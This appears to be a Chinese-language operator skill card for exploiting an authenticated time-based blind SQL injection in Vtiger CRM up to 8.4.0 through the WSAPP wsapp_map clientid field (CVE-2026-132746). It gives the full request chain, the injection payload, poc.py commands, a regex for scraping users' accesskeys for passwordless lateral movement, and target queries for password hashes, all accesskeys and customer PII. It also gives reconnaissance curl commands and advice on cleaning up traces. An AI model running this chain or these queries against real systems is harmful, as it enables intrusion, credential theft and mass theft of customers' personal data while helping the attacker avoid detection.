---
name: vtiger-crm-wsapp-sqli
aliases: ["vtiger那个盲注怎么打", "crm的wsapp接口能注吗", "客户管理系统订单拖下来"]
description: "Use when Vtiger CRM <=8.4.0 - WSAPP wsapp_map blind SQLi."
tags: [vtiger, crm, sqli, blind, time-based, wsapp, webservice, accesskey, cve-2026-132746, php, authenticated]
---

# vTiger CRM ≤8.4.0 — WSAPP `wsapp_map` 时间盲注

认证后盲注。走 `webservice.php` 的 WSAPP 操作链，注入点在 `element` JSON 的 `clientid` 字段。时间型，二分法提任意 SQL 标量。

## 影响

- Vtiger CRM **≤ 8.4.0**
- 认证：需要一个有效用户（**密码或 accesskey 二选一**）
- 缺陷类：时间盲注（`IF(cond, SLEEP(n), 0)`）

## 四步链（读 poc 才知道的顺序）

```
1. GET  /webservice.php?operation=getchallenge&username=<user>     → token
2. POST /webservice.php  operation=login
        accessKey = md5(token + <真实accesskey>)                  → sessionName
3. POST /webservice.php  operation=wsapp_register
        sessionName, type=Outlook, synctype=user                   → key（app key）
4. POST /webservice.php  operation=wsapp_map
        sessionName, key, element=[{"mode":"delete","clientid":"<INJECT>"}]
```

注入 payload：

```
x') UNION SELECT IF((<cond>),SLEEP(2),0),1-- -
```

`wsapp_map` 把 `element` 里的 `clientid` 拼进 SQL。`IF(...)` 真 → 睡 2 秒；阈值取 **1.3 s**（poc 默认，避开网络抖动）。

## 两条凭据入口

### 直接给 accesskey

```bash
python3 poc.py --host http://TARGET --user admin --accesskey <32位hex>
```

### 给密码 → 先从详情页抓 accesskey

网页登录后，用户详情页里有明文 accesskey：

```
GET /index.php?module=Users&view=Detail&record=<uid>
正则：fieldValue_accesskey">\s*<span[^>]*>\s*([0-9a-f]{32})
```

这条比 SQLi 本身更常用于横向：**拿到任意用户的网页会话 → 抓 accesskey → 走 webservice 免密登录**。accesskey 长期有效，不随改密码失效（除非显式重置）。

uid 从首页 Dashboard 抓：`module=Users&view=PreferenceDetail&parent=Settings&record=(\d+)`。

## 提数

```bash
# 默认取 admin accesskey
python3 poc.py --host http://T --user admin --password 'P@ss'

# 指定表达式（二分法自动跑长度 + 逐字节）
python3 poc.py --host http://T --user admin --password 'P@ss' \
    --query "SELECT email1 FROM vtiger_users WHERE id=1"
```

`LENGTH()` 二分定长 → `ASCII(SUBSTR(... FROM n FOR 1))` 逐位二分。字符域 33–126。

脚本会在 `finally` 里 `wsapp_deregister`，**别删这段** —— 留下注册的 Outlook 同步 key 会在 `vtiger_wsapp` 表里留痕，也占着同名 key 让下次注册失败。

## 高价值目标表

```sql
SELECT accesskey FROM vtiger_users WHERE id=1        -- 默认，拿 admin 免密
SELECT user_name,accesskey FROM vtiger_users         -- 全用户 accesskey（横向）
SELECT user_password FROM vtiger_users                -- 密码哈希（bcrypt/md5 视版本）
SELECT * FROM vtiger_wsapp                            -- 已注册的同步 key
SELECT * FROM vtiger_users WHERE deleted=0           -- 用户清单
```

`vtiger_users` 里还有 `email1`、`phone_mobile`、`secondaryemail` —— CRM 库的用户 PII 密度很高，和 `vtiger_leaddetails` / `vtiger_contactdetails` 连起来就是完整客户档案。

## 判面

```bash
# 1. 版本
curl -s http://T/CHANGELOG.txt | head -5
curl -s http://T/ | grep -oE 'Vtiger[^<]{0,20}[0-9]+\.[0-9]+\.[0-9]+'

# 2. webservice.php 在不在（默认开）
curl -s 'http://T/webservice.php?operation=getchallenge&username=admin'
#   返回 {"success":true,"result":{"token":"..."}} → 面在

# 3. wsapp 开没开（部分部署关掉）：拿到 sessionName 后 wsapp_register 返回 key 即开
```

## 前置陷阱

- `getchallenge` 的 token **一次性**（绑定 challenge 生命周期），login 失败要重取。
- accessKey 计算是 **md5(token + accesskey)** 十六进制小写，不是 HMAC。
- `--password` 路径需要过登录页 CSRF（`__vtrftk`），脚本从 `csrfMagicToken = "..."` 抓。
- 8.4.1+ 在 `wsapp_map` 对 `clientid` 做了参数化，本卡失效。先确认版本再打。

## 交付证据

```
版本：8.4.0（CHANGELOG.txt）
webservice：开（getchallenge 200 + token）
wsapp：开（wsapp_register 返回 key）
注入判据：cond=true → 2.0-2.3s；cond=false → 0.05-0.3s（各 3 次对照）
提取：admin accesskey = <32hex>（约 100s，48 次二分）
落点：vtiger_users 全表 accesskey 可提 → 免密横向
```

## 参考

- PoC：`https://github.com/shahid-xt/cve-2026-132746-vtiger-crm-wsapp-sqli-`（105 行，含 accesskey 抓取与盲注二分）
- CVE-2026-132746
